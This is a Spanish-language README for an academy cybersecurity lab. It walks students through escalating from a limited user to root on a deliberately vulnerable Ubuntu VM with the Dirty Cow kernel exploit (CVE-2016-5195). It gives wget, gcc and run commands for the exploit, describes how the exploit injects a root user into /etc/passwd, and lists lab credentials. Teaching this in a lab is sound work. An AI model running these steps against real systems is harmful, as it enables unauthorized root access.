# Escalamiento de Privilegios usando el Kernel Exploit Dirty Cow
<!-- hide -->

> By [@rosinni](https://github.com/rosinni) and [other contributors](https://github.com/breatheco-de/kernel-exploit-dirtycow-project/graphs/contributors) at [4Geeks Academy](https://4geeksacademy.co/)

[![build by developers](https://img.shields.io/badge/build_by-Developers-blue)](https://4geeks.com)
[![build by developers](https://img.shields.io/twitter/follow/4geeksacademy?style=social&logo=twitter)](https://twitter.com/4geeksacademy)

*Estas instrucciones están [disponibles en español](https://github.com/breatheco-de/kernel-exploit-dirtycow-project/blob/main/README.es.md)*
<!-- endhide -->

<!-- hide -->

### Antes de empezar...

> ¡Te necesitamos! Estos ejercicios se crean y mantienen en colaboración con personas como tú. Si encuentras algún error o falta de ortografía, contribuye y/o repórtalo.

<!-- endhide -->

## 🌱 ¿Cómo empezar este proyecto?

En la academia se encuentra desplegada una máquina virtual con una versión vulnerable de Ubuntu Server (16.04.1), que corre un kernel afectado por la falla **Dirty Cow** (CVE-2016-5195).

Como alumno, ya cuentas con acceso a este sistema mediante un usuario limitado llamado `student`. Tu objetivo será **identificar que el sistema es vulnerable**, **compilar y ejecutar un exploit real**, y **escalar tus privilegios para obtener acceso como root**. Este ejercicio representa una situación realista donde un atacante local, sin privilegios administrativos, logra comprometer completamente el sistema aprovechando una falla en el núcleo del sistema operativo. Los objetivos serán:

- Verificar la versión del kernel de un sistema Linux.
- Compilar un exploit real con `gcc`.
- Escalar privilegios de un usuario limitado a `root`.
- Demostrar el éxito del ataque capturando una flag ubicada en `/root`.

Este tipo de explotación es típica en auditorías de seguridad avanzada y en entornos Red Team. Te permitirá conectar conceptos de bajo nivel del sistema operativo con técnicas ofensivas reales, de forma práctica y guiada.

### Requisitos

* [Máquina Ubuntu vulnerable con kernel `4.4.0-21-generic` (o similar sin parchear)](https://storage.cloud.google.com/cybersecurity-machines/dirty-cow-lab.ova)
* Acceso como usuario no privilegiado a la maquina vulnerable (`student:password123`)



> 🚨 Aviso Legal: Este repositorio contiene una versión limpia y comentada del exploit **Dirty Cow** (CVE-2016-5195), diseñada exclusivamente para fines **educativos**. Esta variante crea un nuevo usuario con privilegios de root explotando una condición de carrera en el subsistema de memoria del kernel de Linux. Este exploit es solo para **uso educativo**. Debe utilizarse en entornos **controlados y legales**, como laboratorios, máquinas virtuales de práctica o clases de ciberseguridad.

## 📝 Instrucciones

### Paso 1: Verificar la versión del kernel

1. Inicia sesión en la máquina vulnerable con el usuario limitado y ejecuta:

    ```bash
    uname -a
    ```

    Esto devuelve algo como:

    ```bash
    Linux dirtycow-lab 4.4.0-31-generic #50-Ubuntu SMP Tue Sep 6 15:42:33 UTC 2016 x86_64 x86_64 x86_64 
    ```
2. Anota la version e investiga cómo explotar esa vulnerabilidad utilizando bases de datos como Exploit-DB, GitHub o searchsploit desde Kali. 
    
    > AYUDA: Para esta práctica **te proporcionamos un exploit funcional y documentado que puedes [descargar](https://raw.githubusercontent.com/breatheco-de/kernel-exploit-dirtycow-project/refs/heads/main/assets/dirty.c)**.


### Paso 2: Descargar el exploit

1. Utiliza el siguiente comando para descargar el archivo `dirty.c` desde el repositorio proporcionado por la academia:

    ```bash
    wget https://raw.githubusercontent.com/breatheco-de/kernel-exploit-dirtycow-project/refs/heads/main/assets/dirty.c
    ```

2. Una vez descargado el archivo, compílalo con gcc:

    ```bash
    gcc dirty.c -o dirty -pthread -lcrypt
    ```
    Esto generará un ejecutable llamado dirty listo para ejecutarse.

3. ejecuta el binario:

    ```bash
    ./dirty
    ```

    Este exploit realiza las siguientes acciones:

    - Crea una copia de seguridad de `/etc/passwd` en `/tmp/passwd.bak`.
    - Inyecta una nueva línea en `/etc/passwd` con un usuario de nivel root:

    ```bash
    username: firefart  
    password: firefart
    ```


## Paso 3: Escalar privilegios

1. Una vez finalizada la ejecución del exploit, cambia de usuario.
2. Verifica que ahora tienes acceso como `root`.
3. Por ultimo captura la flag. Para confirmar el éxito del ataque, lee el contenido del archivo de flag ubicado en el directorio `/root/flag.txt`. Si todo funcionó correctamente, verás el contenido de la flag.
